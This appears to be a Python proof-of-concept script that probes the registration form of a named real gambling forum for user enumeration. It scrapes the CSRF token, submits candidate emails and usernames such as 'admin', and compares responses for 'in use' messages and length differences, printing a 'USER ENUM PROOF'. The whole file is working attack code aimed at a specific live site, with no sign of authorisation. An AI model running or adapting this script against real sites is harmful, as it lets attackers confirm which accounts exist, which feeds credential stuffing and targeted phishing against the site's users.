import requests
import re
import sys

url = "https://forum.1win.com/register/"
headers = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/123.0.0.0",
    "X-Requested-With": "XMLHttpRequest"
}

session = requests.Session()
r = session.get(url, headers=headers)
html = r.text

csrf_match = re.search(r'name="csrfKey" value="([a-f0-9]+)"', html)
if not csrf_match:
    print("Could not find CSRF key")
    sys.exit(1)

csrf = csrf_match.group(1)

def test_field(field_name, value):
    print(f"Testing {field_name}: {value}")
    data = {
        field_name: value,
        "csrfKey": csrf,
    }
    resp = session.post(url, data=data, headers=headers)
    return resp.text

# Test Email
body_email_real = test_field("email_address", "admin@1win.pro")
body_email_fake = test_field("email_address", "fake_user_123456@nonexistent.xyz")

if "in use" in body_email_real or "already" in body_email_real:
    print("Email Enumeration Signal Found!")
else:
    print("No signal in Email response.")

if body_email_real != body_email_fake:
    print("Email Responses Differ!")

# Test Username for final proof
body_user_real = test_field("username", "admin")
body_user_fake = test_field("username", "fake_user_123456")

print("-" * 50)
print("USER ENUM PROOF:")
print(f"Real User Length: {len(body_user_real)}")
print(f"Fake User Length: {len(body_user_fake)}")
if "in use" in body_user_real:
    print("SUCCESS: 'in use' found for 'admin'")
if "in use" not in body_user_fake:
    print("SUCCESS: 'in use' NOT found for fake user")
